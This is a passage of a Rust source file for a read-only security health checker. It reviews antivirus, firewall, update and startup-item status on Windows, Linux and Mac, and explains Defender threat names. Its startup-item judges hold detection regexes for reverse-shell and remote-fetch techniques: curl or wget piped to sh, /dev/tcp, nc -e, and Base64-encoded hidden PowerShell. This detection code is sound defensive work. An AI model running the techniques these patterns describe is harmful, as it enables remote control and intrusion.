// The computer side of the Security and privacy Hand (Bob's security-pc.js, security-linux.js and security-mac.js):
// read-only health checks (antivirus, firewall, updates, what starts by itself, what listens on the network) and
// antivirus scans (Microsoft Defender's MpCmdRun on Windows, ClamAV on Linux). Every command is fixed text with no
// words from the chat in it. Nothing here changes a setting: the Hand never switches protection off, adds
// exclusions, allows or restores a threat, or disables a startup item; it says how the user does that.
//
// Every program and every file of the computer is reached through `Sys`, so tests pass a fake and never run
// PowerShell, MpCmdRun, clamscan or the Linux and Mac commands. Wording differs from Bob's where his had emoji
// marks ("OK:", "Note:", "Warning:", "Danger:" instead), "replicant matrix" (now "computer") or spoke of Bob in the
// third person.

use crate::js;
use serde_json::Value;
use std::path::{Path, PathBuf};
use std::sync::atomic::AtomicBool;
use std::time::Duration;

/// How a program ended: its exit code and output.
#[derive(Debug, Clone, Default, PartialEq)]
pub struct Ran {
    pub code: Option<i32>,
    pub out: String,
    pub err: String,
}

/// The computer as the checks see it. The app's is `Real`; tests pass a fake.
pub trait Sys: Send + Sync {
    /// Runs a fixed program to its end with these extra environment values. Err: "stopped", "timed out", or why it
    /// couldn't start.
    fn run(&self, exe: &str, args: &[String], env: &[(String, String)], stop: &AtomicBool, timeout: Duration) -> Result<Ran, String>;
    /// Starts a program and leaves it running (a full Defender scan takes hours).
    fn start(&self, exe: &str, args: &[String]) -> Result<(), String>;
    fn exists(&self, p: &Path) -> bool;
    fn read(&self, p: &Path) -> Option<String>;
    /// The change time in milliseconds since 1970.
    fn mtime_ms(&self, p: &Path) -> Option<f64>;
    /// A folder's names, sorted (as Node's readdirSync gives them).
    fn list(&self, dir: &Path) -> Option<Vec<String>>;
}

/// The real computer.
pub struct Real;

impl Sys for Real {
    fn run(&self, exe: &str, args: &[String], env: &[(String, String)], stop: &AtomicBool, timeout: Duration) -> Result<Ran, String> {
        use super::office_hand::{Cut, OfficeRun};
        match super::office_hand::Real.program(exe, args, env, stop, timeout) {
            Ok(d) => Ok(Ran { code: d.code, out: d.stdout, err: d.stderr }),
            Err(Cut::Stopped) => Err("stopped".into()),
            Err(Cut::TimedOut) => Err("timed out".into()),
            Err(Cut::NoStart(w)) => Err(w),
        }
    }
    fn start(&self, exe: &str, args: &[String]) -> Result<(), String> {
        let mut c = std::process::Command::new(exe);
        c.args(args).stdin(std::process::Stdio::null()).stdout(std::process::Stdio::null()).stderr(std::process::Stdio::null());
        crate::no_data_out::apply(&mut c);
        #[cfg(windows)]
        {
            use std::os::windows::process::CommandExt;
            c.creation_flags(0x0800_0000 | 0x0000_0008); // CREATE_NO_WINDOW | DETACHED_PROCESS
        }
        c.spawn().map(|_| ()).map_err(|e| crate::runner::spawn_words(exe, &e))
    }
    fn exists(&self, p: &Path) -> bool {
        p.exists()
    }
    fn read(&self, p: &Path) -> Option<String> {
        std::fs::read_to_string(p).ok()
    }
    fn mtime_ms(&self, p: &Path) -> Option<f64> {
        std::fs::metadata(p).ok()?.modified().ok()?.duration_since(std::time::UNIX_EPOCH).ok().map(|d| d.as_millis() as f64)
    }
    fn list(&self, dir: &Path) -> Option<Vec<String>> {
        let mut v: Vec<String> = std::fs::read_dir(dir).ok()?.flatten().map(|e| e.file_name().to_string_lossy().into_owned()).collect();
        v.sort();
        Some(v)
    }
}

/// What a check needs to know about the computer: its environment keys, the home folder and the clock.
pub struct Here<'a> {
    pub sys: &'a dyn Sys,
    pub env: &'a std::collections::BTreeMap<String, String>,
    pub home: PathBuf,
    pub now: f64,
    pub stop: &'a AtomicBool,
}

impl Here<'_> {
    fn key(&self, k: &str) -> Option<&str> {
        self.env.get(k).map(String::as_str).filter(|s| !s.is_empty())
    }
    /// security-linux.js quiet: a fixed program's output, or "" when it failed with none.
    fn quiet(&self, exe: &str, args: &[&str]) -> String {
        let a: Vec<String> = args.iter().map(|s| s.to_string()).collect();
        match self.sys.run(exe, &a, &[], self.stop, Duration::from_secs(15)) {
            Ok(r) => r.out,
            Err(_) => String::new(),
        }
    }
    /// security-mac.js runFixed: output and error output together, or "".
    fn fixed(&self, exe: &str, args: &[&str]) -> String {
        let a: Vec<String> = args.iter().map(|s| s.to_string()).collect();
        match self.sys.run(exe, &a, &[], self.stop, Duration::from_secs(20)) {
            Ok(r) => format!("{}{}", r.out, r.err),
            Err(_) => String::new(),
        }
    }
}

const MARK: [&str; 4] = ["OK:", "Note:", "Warning:", "Danger:"];

fn ago(d: Option<i64>) -> String {
    match d {
        None => "never (or unknown)".into(),
        Some(0) => "today".into(),
        Some(1) => "yesterday".into(),
        Some(d) => format!("{d} days ago"),
    }
}

/// Date.parse of an ISO-like time ("2026-03-01T10:00:00" is local time in Node; read as UTC here, a day at most off).
fn parse_time(s: &str) -> Option<f64> {
    let b = s.as_bytes();
    if b.len() < 10 || b[4] != b'-' || b[7] != b'-' {
        return None;
    }
    let n = |a: usize, z: usize| s.get(a..z).and_then(|x| x.parse::<i64>().ok());
    let (y, m, d) = (n(0, 4)?, n(5, 7)?, n(8, 10)?);
    let (h, mi, se) = if b.len() >= 19 { (n(11, 13).unwrap_or(0), n(14, 16).unwrap_or(0), n(17, 19).unwrap_or(0)) } else { (0, 0, 0) };
    let (y2, m2) = if m <= 2 { (y - 1, m + 9) } else { (y, m - 3) };
    let era = y2.div_euclid(400);
    let yoe = y2 - era * 400;
    let doy = (153 * m2 + 2) / 5 + d - 1;
    let doe = yoe * 365 + yoe / 4 - yoe / 100 + doy;
    let days = era * 146_097 + doe - 719_468;
    Some((((days * 24 + h) * 60 + mi) * 60 + se) as f64 * 1000.0)
}

/// Whole days from an ISO time to now.
pub fn age(iso: &str, now: f64) -> Option<i64> {
    parse_time(iso).map(|t| ((now - t) / 86_400_000.0).floor() as i64)
}

fn days_ago(ms: f64, now: f64) -> Option<i64> {
    (ms > 0.0).then(|| ((now - ms) / 86_400_000.0).floor() as i64)
}

fn s(v: &Value) -> String {
    js::string_or_empty(Some(v))
}

fn t(v: &Value) -> bool {
    js::truthy(Some(v))
}

fn n(v: &Value) -> f64 {
    v.as_f64().unwrap_or(0.0)
}

include!("security_ps.rs");

fn ps_script(area: &str) -> &'static str {
    PS.iter().find(|(k, _)| *k == area).map(|x| x.1).unwrap_or("")
}

/// security-pc.js runPs: one fixed script; its JSON answer.
pub fn run_ps(h: &Here, area: &str, extra: &[(String, String)], timeout: Duration) -> Result<Value, String> {
    let exe = h.key("BOB_POWERSHELL").map(str::to_string).or_else(|| cfg!(windows).then(|| "powershell.exe".to_string()));
    let Some(exe) = exe else { return Err("These checks need Windows (PowerShell).".into()) };
    let args: Vec<String> = ["-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-Command", ps_script(area)].iter().map(|x| x.to_string()).collect();
    let r = h.sys.run(&exe, &args, extra, h.stop, timeout).map_err(|e| match e.as_str() {
        "timed out" => "the check took too long and was stopped".to_string(),
        _ => e,
    })?;
    let out = js::trim(&r.out);
    let Some(at) = out.find(['[', '{']) else {
        let line = js::trim(&r.err).split('\n').next().unwrap_or("").to_string();
        return Err(js::slice(if line.is_empty() { "no answer from Windows" } else { &line }, 200));
    };
    serde_json::from_str(&out[at..]).map_err(|_| "Windows gave an answer I could not read".to_string())
}

// ---------------------------------------------------------------- Windows: reading the answers

fn threat_status(n: i64) -> Option<&'static str> {
    Some(match n {
        0 => "unknown",
        1 => "found, nothing done yet",
        2 => "cleaned",
        3 => "quarantined (locked away, can't run)",
        4 => "removed",
        5 => "allowed by someone on this computer",
        6 => "blocked",
        102 => "quarantine FAILED",
        103 => "removal FAILED",
        104 => "allow failed",
        105 => "abandoned",
        107 => "block FAILED",
        _ => return None,
    })
}

fn severity(n: i64) -> &'static str {
    match n {
        0 => "unknown",
        1 => "low",
        2 => "moderate",
        4 => "high",
        5 => "severe",
        _ => "unknown",
    }
}

fn threat_type(t: &str) -> Option<&'static str> {
    Some(match t {
        "trojan" => "a Trojan: a program pretending to be something harmless that does something bad behind your back",
        "trojandownloader" => "a downloader: its job is to fetch more malware",
        "trojandropper" => "a dropper: it carries other malware inside it and unpacks it",
        "trojanspy" => "spyware: it watches what you do and sends it somewhere",
        "pws" => "a password stealer: it goes after saved passwords and logins",
        "backdoor" => "a backdoor: it lets someone control this computer from far away",
        "ransom" => "ransomware: it locks or scrambles files and asks for money",
        "worm" => "a worm: it spreads itself to other computers or drives",
        "virus" => "a virus: it copies itself into other files",
        "exploit" => "an exploit: code that abuses a bug to get in",
        "hacktool" => "a hacking tool: not always malware (some admin and game-cheat tools land here), but worth knowing why it is there",
        "pua" => "a potentially unwanted app: bundled junk, adware or a sneaky installer, not usually dangerous but rarely wanted",
        "pup" => "a potentially unwanted app: bundled junk, adware or a sneaky installer",
        "adware" => "adware: it shows ads or changes your browser",
        "browsermodifier" => "something that changes your browser settings without asking",
        "settingsmodifier" => "something that changes Windows or browser settings without asking",
        "behavior" => "a behaviour alert: something DID something suspicious (Defender watched it act), rather than matching a known file",
        "misleading" => "a misleading app: scareware or fake \"PC cleaner\" style warnings",
        "joke" => "a joke program: annoying, not harmful",
        "program" => "a program Defender thinks you may not want (often a tool that can be misused)",
        "tool" => "a tool that can be misused",
        "dos" => "a denial-of-service tool",
        "monitoringtool" => "a monitoring tool: it records what someone does on this computer",
        "remoteaccess" => "a remote-access tool: legitimate ones exist, but scammers use them too",
        "spammer" => "a spam sender",
        "virtool" => "a tool used to build or hide malware",
        "phish" => "a phishing page or file: it tries to trick you into typing a password or card number",
        "constructor" => "a malware construction kit",
        "ddos" => "a denial-of-service tool",
        "softwarebundler" => "a bundler: it installs extra programs alongside the one you wanted",
        _ => return None,
    })
}

fn suffix_says(s: &str) -> Option<&'static str> {
    Some(match s {
        "ml" => "spotted by Defender's machine-learning guess, not a known-file match, so false alarms happen more often",
        "cl" => "spotted with help from Microsoft's cloud",
        "mtb" => "spotted from how it behaved",
        "rfn" => "spotted by reputation (few people have this file)",
        _ => return None,
    })
}

/// explainThreat: a Defender name (Type:Platform/Family.Variant!Suffix) in plain words.
pub fn explain_threat(name: &str) -> String {
    let Some(m) = super::jsre::first(r"^([A-Za-z]+):([A-Za-z0-9]+)\/([^.!]+)(?:\.([^!]+))?(?:!(\w+))?", "", name) else {
        return if name.is_empty() { "unknown".into() } else { "a detection Defender names in its own way".into() };
    };
    let g = |i: usize| m.get(i).cloned().flatten().map(|x| x.1).unwrap_or_default();
    let (ty, platform, family, suffix) = (g(1), g(2), g(3), g(5));
    let kind = threat_type(&ty.to_lowercase()).map(str::to_string).unwrap_or_else(|| format!("a \"{ty}\" detection"));
    let test = |p: &str| super::jsre::test(p, "i", &platform);
    let where_ = if test("^win|^msil") {
        if platform.to_lowercase() == "msil" { "a .NET program".to_string() } else { "a Windows program".to_string() }
    } else if test("^js|^vbs|^html|^powershell|^bat|^python") {
        format!("a {platform} script or page")
    } else if test("^o97m|^x97m|^w97m") {
        "an Office document with macros".into()
    } else if test("^pdf") {
        "a PDF".into()
    } else if test("^andr") {
        "an Android app".into()
    } else if test("^linux") {
        "a Linux program".into()
    } else {
        platform.clone()
    };
    let tail = match suffix_says(&suffix.to_lowercase()) {
        Some(x) if !suffix.is_empty() => format!("; {x}"),
        _ => String::new(),
    };
    format!("{kind}. It targets {where_}; the family name is \"{family}\"{tail}.")
}

/// sayOverview: Defender, the firewall, updates and UAC in plain words.
pub fn say_overview(o: &Value, now: f64) -> String {
    let mut lines: Vec<String> = Vec::new();
    let d = &o["defender"];
    let others: Vec<&Value> = o["av"].as_array().into_iter().flatten().filter(|a| !super::jsre::test("defender", "i", &s(&a["name"]))).collect();
    let names = |l: &[&Value]| l.iter().map(|a| s(&a["name"])).collect::<Vec<_>>().join(", ");
    if t(d) {
        let on = t(&d["on"]);
        lines.push(if on && t(&d["realtime"]) {
            "OK: Microsoft Defender antivirus is on, with real-time protection.".into()
        } else if on {
            "Warning: Defender is on but REAL-TIME protection is off, so files aren't checked as they arrive.".into()
        } else if !others.is_empty() {
            format!("Note: Defender is resting because another antivirus is in charge: {}.", names(&others))
        } else {
            "Warning: Defender antivirus is OFF and no other antivirus reports in.".into()
        });
        let sig = n(&d["sigAgeDays"]);
        if sig > 3.0 {
            lines.push(format!("Warning: Its virus definitions are {} days old. Fresh ones come daily; I can fetch them (defender_scan with update).", js::num_text(sig)));
        } else if on {
            lines.push(format!("OK: Virus definitions are fresh (updated {}).", ago(age(&s(&d["sigUpdated"]), now))));
        }
        if on {
            lines.push(if t(&d["tamper"]) { "OK: Tamper protection is on (other programs can't switch Defender off).".into() } else { "Warning: Tamper protection is off: malware could switch Defender off. Turn it on in Windows Security > Virus & threat protection > Manage settings.".to_string() });
            let q = age(&s(&d["quickScan"]), now);
            lines.push(format!("{} Last quick scan: {}. Last full scan: {}.", if q.is_none_or(|q| q > 14) { "Warning:" } else { "OK:" }, ago(q), ago(age(&s(&d["fullScan"]), now))));
        }
    } else if !others.is_empty() {
        let each: Vec<String> = others.iter().map(|a| {
            let st = n(&a["state"]) as i64;
            format!("{}{}{}", s(&a["name"]), if st & 0x1000 != 0 { " (on)" } else { " (off)" }, if st & 0x10 != 0 { ", out of date" } else { "" })
        }).collect();
        lines.push(format!("Note: Antivirus reporting to Windows: {}.", each.join("; ")));
    } else {
        lines.push("Warning: I couldn't read Defender's status (it may be managed by another antivirus or by work settings).".into());
    }
    let fw: Vec<&Value> = o["firewall"].as_array().into_iter().flatten().collect();
    if !fw.is_empty() {
        let offs: Vec<String> = fw.iter().filter(|f| !t(&f["on"])).map(|f| s(&f["name"])).collect();
        lines.push(if offs.is_empty() { "OK: Windows Firewall is on for every network type.".into() } else { format!("Warning: Windows Firewall is OFF for: {}. Turn it back on in Windows Security > Firewall & network protection.", offs.join(", ")) });
    }
    let upd = if t(&o["lastUpdate"]) { s(&o["lastUpdate"]) } else { s(&o["lastHotfix"]) };
    if !upd.is_empty() {
        let a = age(&upd, now);
        let old = a.is_some_and(|a| a > 45);
        lines.push(format!("{} Windows updates: last installed {}.{}", if old { "Warning:" } else { "OK:" }, ago(a), if old { " Check Settings > Windows Update." } else { "" }));
    }
    if o["uac"].as_f64() == Some(0.0) {
        lines.push("Warning: User Account Control (the \"allow this app to make changes?\" box) is switched off, so programs can get admin rights without asking.".into());
    }
    lines.join("\n")
}

/// sayThreats: what Defender found lately, explained.
pub fn say_threats(r: &Value) -> String {
    let list: Vec<&Value> = r["detections"].as_array().into_iter().flatten().collect();
    if list.is_empty() {
        return if t(&r["err"]) && super::jsre::test("denied|access", "i", &s(&r["err"])) {
            "Windows wouldn't show me the detection history (it can need admin). Open Windows Security > Virus & threat protection > Protection history to see it.".into()
        } else {
            "OK: Defender has no detections on record. Nothing found lately.".into()
        };
    }
    let each: Vec<String> = list.iter().enumerate().map(|(i, x)| {
        let name = s(&x["name"]);
        let files = x["files"].as_array().into_iter().flatten().map(|f| super::jsre::replace(r"^\w+:_", "", &s(f), "")).collect::<Vec<_>>().join(", ");
        let st = n(&x["status"]) as i64;
        format!(
            "{}. {}, {} severity, {}: {}{}.\n   What it is: {}{}",
            i + 1,
            if name.is_empty() { "(unnamed)".to_string() } else { name.clone() },
            severity(n(&x["severity"]) as i64),
            if t(&x["when"]) { s(&x["when"]).replacen('T', " ", 1) } else { "unknown time".into() },
            threat_status(st).map(str::to_string).unwrap_or_else(|| format!("status {st}")),
            if t(&x["active"]) { " (STILL ACTIVE)" } else { "" },
            explain_threat(&name),
            if files.is_empty() { String::new() } else { format!("\n   Where: {files}") }
        )
    }).collect();
    format!("{}\n\nTo restore, allow or remove one, open Windows Security > Virus & threat protection > Protection history. The Security Hand never does those itself.", each.join("\n"))
}

/// A startup item's verdict: level and why.
pub struct Judged {
    pub level: usize,
    pub why: Vec<String>,
}

/// judgeStartup (Windows).
pub fn judge_startup(i: &Value) -> Judged {
    let mut why = Vec::new();
    let mut level = 0;
    let cmd = s(&i["command"]);
    let exe = s(&i["exe"]);
    let sig = s(&i["sig"]);
    let script_hosts = r"\b(powershell|pwsh|wscript|cscript|mshta|rundll32|regsvr32|cmd(\.exe)?\s+\/c|conhost|bitsadmin|certutil)\b";
    if !exe.is_empty() && i["exists"] == Value::Bool(false) {
        why.push("the program it points to is missing (left behind by something uninstalled, usually harmless)".to_string());
        level = level.max(1);
    }
    if t(&i["exists"]) && !sig.is_empty() && sig != "Valid" {
        why.push(if sig == "NotSigned" { "not signed by its maker".into() } else { format!("its signature is {sig}") });
        level = level.max(1);
    }
    if !exe.is_empty() && super::jsre::test(r"\\(appdata|temp|tmp|downloads|users\\public|programdata\\[^\\]+\.(exe|bat))\\?", "i", &exe) && sig != "Valid" {
        why.push("runs from a user folder like AppData or Temp, where malware likes to hide".into());
        level = level.max(2);
    }
    if super::jsre::test(script_hosts, "i", &cmd) {
        why.push("starts through a script or Windows tool rather than a normal program".into());
        level = level.max(1);
    }
    if super::jsre::test(r"(^|\\)conhost\.exe$", "i", &exe) {
        why.push("the signature shown is for conhost.exe, the Windows console host it runs through, not for the command it starts".into());
    }
    if js::trim(&cmd).is_empty() && t(&i["com"]) {
        why.push(format!("runs a Windows component (COM handler {}) instead of a program file, which is common for tasks Windows and big apps set up; there's no file to check", s(&i["com"])));
    }
    if super::jsre::test(r"-e(nc|ncodedcommand)?\s+[A-Za-z0-9+/=]{20,}|frombase64string", "i", &cmd) {
        why.push("hides its command in scrambled (Base64) text".into());
        level = 3;
    }
    if super::jsre::test(r"-w(indowstyle)?\s+h(idden)?\b", "i", &cmd) {
        why.push("runs in a hidden window".into());
        level = level.max(2);
    }
    if super::jsre::test(r"https?:\/\/", "i", &cmd) && super::jsre::test(script_hosts, "i", &cmd) {
        why.push("fetches something from the internet when it starts".into());
        level = 3;
    }
    Judged { level, why }
}

fn say_items(items: Vec<(Value, Judged)>, name_key: &str, off_word: &str, signer: bool) -> (Vec<String>, usize) {
    let mut items = items;
    items.sort_by(|a, b| b.1.level.cmp(&a.1.level));
    let worry = items.iter().filter(|(_, j)| j.level >= 2).count();
    let lines = items.iter().map(|(i, j)| {
        format!(
            "{} {}{}: {}. {}{}\n   {}",
            MARK[j.level],
            s(&i[name_key]),
            if t(&i["off"]) || t(&i["disabled"]) { off_word } else { "" },
            s(&i["where"]),
            if signer && t(&i["signer"]) { format!("Signed by {}. ", s(&i["signer"])) } else { String::new() },
            if j.why.is_empty() { "Looks normal.".to_string() } else { format!("Note: {}.", j.why.join("; ")) },
            js::slice(&s(&i["command"]), 220)
        )
    }).collect();
    (lines, worry)
}

/// sayStartup (Windows).
pub fn say_startup(r: &Value) -> String {
    let items: Vec<(Value, Judged)> = r["items"].as_array().into_iter().flatten().map(|i| (i.clone(), judge_startup(i))).collect();
    if items.is_empty() {
        return "Nothing extra starts with Windows (besides Windows itself).".into();
    }
    let count = items.len();
    let (lines, worry) = say_items(items, "name", " (switched off in Task Manager)", true);
    format!("{count} things start with Windows{}:\n{}\n\nTo stop one starting: Task Manager > Startup apps (right-click, Disable), or Task Scheduler for scheduled tasks. The Security Hand only looks; it doesn't switch these off.", if worry > 0 { format!(", and {worry} deserve a closer look") } else { String::new() }, lines.join("\n"))
}

/// One listening port.
#[derive(Debug, Clone, PartialEq)]
pub struct Listen {
    pub addr: String,
    pub port: u32,
    pub pid: u32,
    pub proc_: String,
}

fn listens(v: &Value) -> Vec<Listen> {
    v["listen"].as_array().into_iter().flatten().map(|x| Listen { addr: s(&x["addr"]), port: n(&x["port"]) as u32, pid: n(&x["pid"]) as u32, proc_: s(&x["proc"]) }).collect()
}

fn known_port(os: &str, port: u32) -> Option<&'static str> {
    Some(match (os, port) {
        (_, 7787) => "Lightsmith itself",
        (_, 7777) => "Bob",
        (_, 11434) => "Ollama",
        (_, 3000) => "a local web app",
        (_, 8188) => "ComfyUI",
        ("win", 135) => "Windows RPC (normal)",
        ("win", 139) => "Windows file sharing, old style",
        ("win", 445) => "Windows file sharing (SMB)",
        ("win", 5040) => "Windows device service (normal)",
        ("win", 7680) => "Windows Update delivery (normal)",
        ("win", 5357) => "Windows network discovery",
        ("win", 3389) => "Remote Desktop: lets people sign in to this computer from the network",
        ("win", 5900) => "VNC remote control",
        ("win", 22) => "SSH remote sign-in",
        ("linux", 22) => "SSH remote sign-in",
        ("linux", 53) => "the local name lookup service (normal)",
        ("linux", 631) => "printing (CUPS, normal)",
        ("linux", 5353) => "local network discovery (normal)",
        ("linux", 3389) => "Remote Desktop",
        ("linux", 5900) => "VNC remote control",
        ("mac", 5000) | ("mac", 7000) => "AirPlay Receiver (normal on a Mac)",
        ("mac", 22) => "Remote Login (SSH): lets people sign in from the network",
        ("mac", 5900) => "Screen Sharing: remote control of this Mac",
        ("mac", 3283) => "Apple Remote Desktop",
        ("mac", 445) => "File Sharing (SMB)",
        ("mac", 548) => "File Sharing (AFP, old style)",
        _ => return None,
    })
}

/// sayNetwork, sayNetworkLinux and sayMacNetwork: what listens for other computers, and what only for this one.
pub fn say_network(os: &str, list: &[Listen]) -> String {
    let mut rows: Vec<&Listen> = Vec::new();
    for x in list {
        if !rows.iter().any(|y| y.port == x.port && y.addr == x.addr) {
            rows.push(x);
        }
    }
    let open_re = if os == "mac" { r"^(0\.0\.0\.0|::|\*)$" } else { r"^(0\.0\.0\.0|::)$" };
    let local_re = if os == "mac" { r"^(127\.|::1|localhost)" } else { r"^(127\.|::1)" };
    let open: Vec<&&Listen> = rows.iter().filter(|x| super::jsre::test(open_re, "", &x.addr)).collect();
    let local: Vec<&&Listen> = rows.iter().filter(|x| super::jsre::test(local_re, "", &x.addr)).collect();
    let say = |x: &Listen| {
        let who = if !x.proc_.is_empty() { x.proc_.clone() } else if os == "linux" { "(a system program)".into() } else { format!("pid {}", x.pid) };
        format!("{} {who}{}", x.port, known_port(os, x.port).map(|k| format!(" ({k})")).unwrap_or_default())
    };
    let risky_ports: &[u32] = if os == "mac" { &[22, 5900, 3283, 23, 21] } else { &[3389, 5900, 22, 23, 21] };
    let risky: Vec<String> = open.iter().filter(|x| risky_ports.contains(&x.port)).map(|x| say(x)).collect();
    let join = |l: &[&&Listen]| {
        let v: Vec<String> = l.iter().map(|x| say(x)).collect();
        if v.is_empty() { "none".to_string() } else { v.join(", ") }
    };
    let gate = if os == "linux" { "a firewall, if one is on, still decides who gets in" } else { "the firewall still decides who gets in" };
    let this = if os == "mac" { "this Mac" } else { "this computer" };
    let risky_line = if risky.is_empty() {
        String::new()
    } else if os == "mac" {
        format!("\nWarning: Remote sign-in or screen sharing is open: {}. If you don't use it, switch it off in System Settings > General > Sharing.", risky.join(", "))
    } else {
        format!("\nWarning: Remote sign-in is open: {}. If you don't use it, switch it off.", risky.join(", "))
    };
    let tail = if os == "win" { " Your router keeps these away from the internet unless port forwarding or UPnP opens them." } else { "" };
    format!("{} listening to other computers on your network ({gate}): {}.\n{} only reachable from {this}: {}.{risky_line}\nOnly programs you recognise should be on the first list.{tail}", open.len(), join(&open), local.len(), join(&local))
}

// ---------------------------------------------------------------- Linux

/// clamscan: where ClamAV is, if it is (BOB_CLAMSCAN for tests, else the usual places).
pub fn clamscan(h: &Here) -> Option<String> {
    if let Some(e) = h.key("BOB_CLAMSCAN") {
        return Some(e.to_string());
    }
    ["/usr/bin/clamscan", "/usr/local/bin/clamscan", "/bin/clamscan"].iter().find(|p| h.sys.exists(Path::new(p))).map(|p| p.to_string())
}

/// gatherOverview and sayOverviewLinux.
pub fn linux_overview(h: &Here) -> String {
    let active = |unit: &str| js::trim(&h.quiet("systemctl", &["is-active", unit])) == "active";
    let firewall: Vec<&str> = ["ufw", "firewalld", "nftables"].into_iter().filter(|u| active(u)).collect();
    let mt = |p: &str| h.sys.mtime_ms(Path::new(p)).unwrap_or(0.0);
    let clam_db = ["/var/lib/clamav/daily.cld", "/var/lib/clamav/daily.cvd"].iter().map(|p| mt(p)).fold(0.0, f64::max);
    let last_update = ["/var/log/apt/history.log", "/var/log/dnf.rpm.log", "/var/log/dnf.log", "/var/log/pacman.log", "/var/log/zypp/history"].iter().map(|p| mt(p)).fold(0.0, f64::max);
    let clam = clamscan(h).is_some();
    let clamd = active("clamav-daemon") || active("clamd@scan");
    let reboot = h.sys.exists(Path::new("/var/run/reboot-required")) || h.sys.exists(Path::new("/run/reboot-required"));
    let secure_boot = super::jsre::test("SecureBoot enabled", "i", &h.quiet("mokutil", &["--sb-state"]));
    let mut lines: Vec<String> = Vec::new();
    if clam {
        let d = days_ago(clam_db, h.now);
        lines.push(format!("OK: ClamAV is installed{}.", if clamd { " and its scanner service is running" } else { " (it scans when asked; it doesn't watch files as they arrive)" }));
        lines.push(if d.is_none_or(|d| d > 3) { format!("Warning: ClamAV's virus definitions were last updated {}. Your system updates them with freshclam (it runs by itself when the clamav-freshclam service is on).", ago(d)) } else { format!("OK: ClamAV's virus definitions are fresh ({}).", ago(d)) });
    } else {
        lines.push("Note: No antivirus is installed. That is normal on Linux: keeping the system updated and only installing from your distro's software centre does most of the work. If you want a scanner for downloads, install ClamAV from the software centre, and I can use it.".into());
    }
    lines.push(if firewall.is_empty() { "Note: I don't see a firewall service running (ufw, firewalld or nftables). Many desktop distros ship with it off; your router still keeps the internet out. You can turn one on in your distro's firewall settings (for example \"Firewall Configuration\" or gufw).".into() } else { format!("OK: A firewall is running ({}).", firewall.join(", ")) });
    if last_update > 0.0 {
        let u = days_ago(last_update, h.now);
        let old = u.is_some_and(|u| u > 14);
        lines.push(format!("{} Last system update: {}.{}", if old { "Warning:" } else { "OK:" }, ago(u), if old { " Run your software updater; Linux security fixes arrive through it." } else { "" }));
    } else {
        lines.push("Note: I couldn't tell when the system last updated. Your software updater shows it.".into());
    }
    if reboot {
        lines.push("Warning: An update is waiting for a restart to finish (some fixes only take effect after one).".into());
    }
    if secure_boot {
        lines.push("OK: Secure Boot is on.".into());
    }
    lines.join("\n")
}

/// gatherStartup (Linux): autostart entries, systemd user services and crontab lines.
pub fn linux_startup_items(h: &Here) -> Vec<Value> {
    let mut items = Vec::new();
    let config = h.key("XDG_CONFIG_HOME").map(PathBuf::from).unwrap_or_else(|| h.home.join(".config"));
    for (dir, where_) in [(config.join("autostart"), "Your account (autostart)"), (PathBuf::from("/etc/xdg/autostart"), "Everyone (autostart)")] {
        for n in h.sys.list(&dir).unwrap_or_default().into_iter().filter(|n| n.ends_with(".desktop")) {
            let text = h.sys.read(&dir.join(&n)).unwrap_or_default();
            let get = |k: &str| super::jsre::first(&format!(r"^{k}\s*=\s*(.*)$"), "m", &text).and_then(|m| m.get(1).cloned().flatten()).map(|x| x.1).unwrap_or_default();
            let name = get("Name");
            let off = super::jsre::test(r"^\s*(true)\s*$", "i", &get("Hidden")) || super::jsre::test(r"^\s*false\s*$", "i", &get("X-GNOME-Autostart-enabled"));
            items.push(serde_json::json!({ "name": if name.is_empty() { n.trim_end_matches(".desktop").to_string() } else { name }, "where": where_, "command": get("Exec"), "off": off }));
        }
    }
    for line in h.quiet("systemctl", &["--user", "list-unit-files", "--state=enabled", "--no-legend", "--no-pager"]).split('\n') {
        let unit = js::trim(line).split_whitespace().next().unwrap_or("").to_string();
        if !unit.is_empty() && super::jsre::test(r"\.(service|timer)$", "", &unit) {
            let raw = h.quiet("systemctl", &["--user", "show", "-p", "ExecStart", "--value", &unit]);
            let cmd = js::trim(&super::jsre::replace_js(r"^\{ path=([^ ;]+).*?argv\[\]=([^;]*);.*$", "", js::trim(&raw), "$2")).to_string();
            items.push(serde_json::json!({ "name": unit, "where": "Your account (systemd user service)", "command": if cmd.is_empty() { unit.clone() } else { cmd } }));
        }
    }
    for line in h.quiet("crontab", &["-l"]).split('\n') {
        let l = js::trim(line);
        if !l.is_empty() && !l.starts_with('#') && !super::jsre::test(r"^\w+=", "", l) {
            items.push(serde_json::json!({ "name": "crontab line", "where": "Your account (crontab)", "command": l }));
        }
    }
    items
}

/// judgeStartupLinux.
pub fn judge_startup_linux(i: &Value) -> Judged {
    let mut why = Vec::new();
    let mut level = 0;
    let cmd = s(&i["command"]);
    if super::jsre::test(r"\b(curl|wget)\b[^|;]*\|\s*(ba|z|da)?sh\b|\bbase64\s+-d\b[^|]*\|\s*(ba)?sh\b|\/dev\/tcp\/|\bnc(at)?\s+-e\b", "i", &cmd) {
        why.push("fetches and runs something from the internet, or opens a remote connection".to_string());
        level = 3;
    }
    if super::jsre::test(r#"(^|[\s"'=])(\/tmp\/|\/var\/tmp\/|\/dev\/shm\/|~?\/?[^\s]*\/(Downloads|\.cache)\/)"#, "", &cmd) {
        why.push("runs from a temporary or Downloads folder, where malware likes to hide".into());
        level = level.max(2);
    }
    let first_word = cmd.split_whitespace().next().unwrap_or("");
    if super::jsre::test(r"\/\.[^/\s]+\/[^/\s]+$", "", first_word) && !super::jsre::test(r"\/\.local\/|\/\.config\/", "", &cmd) {
        why.push("runs from a hidden folder".into());
        level = level.max(2);
    }
    if s(&i["where"]).contains("crontab") && cmd.contains("@reboot") {
        why.push("a crontab line that runs at every start".into());
        level = level.max(1);
    }
    Judged { level, why }
}

/// sayStartupLinux.
pub fn say_startup_linux(items: &[Value]) -> String {
    if items.is_empty() {
        return "Nothing extra starts when you sign in (besides your desktop itself).".into();
    }
    let judged: Vec<(Value, Judged)> = items.iter().map(|i| (i.clone(), judge_startup_linux(i))).collect();
    let (lines, worry) = say_items(judged, "name", " (switched off)", false);
    format!("{} things start when you sign in{}:\n{}\n\nTo stop one starting: your desktop's \"Startup Applications\" or \"Autostart\" settings. Services started by the system itself (not listed here) are managed by your distro. The Security Hand only looks; it doesn't switch these off.", items.len(), if worry > 0 { format!(", and {worry} deserve a closer look") } else { String::new() }, lines.join("\n"))
}

/// gatherNetwork (Linux): listening sockets from ss.
pub fn parse_ss(out: &str) -> Vec<Listen> {
    let mut list = Vec::new();
    for line in out.split('\n') {
        let f: Vec<&str> = js::trim(line).split_whitespace().collect();
